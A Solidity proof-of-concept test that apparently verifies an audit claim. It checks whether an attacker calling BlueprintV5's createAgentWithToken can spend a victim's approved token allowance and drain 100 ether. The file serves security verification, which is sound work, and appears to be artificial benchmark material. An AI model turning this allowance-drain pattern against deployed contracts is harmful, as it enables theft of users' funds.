// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Admin enables the payment token and sets the create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100 ether);

        // Victim funds and approves BlueprintV5 (normal protocol setup).
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker also funds/approves so the call succeeds and we can observe the payer.
        mockToken.mint(attacker, 1000 ether);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("L03-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        // Attacker calls createAgentWithToken. If fromAddress were attacker-controlled,
        // the victim's allowance would be used and the victim would lose 100 ether.
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        // Harmful outcome expected by the claim: victim drained by 100 ether.
        assertEq(mockToken.balanceOf(victim), 900 ether, "victim was not drained via createAgentWithToken");
    }
}
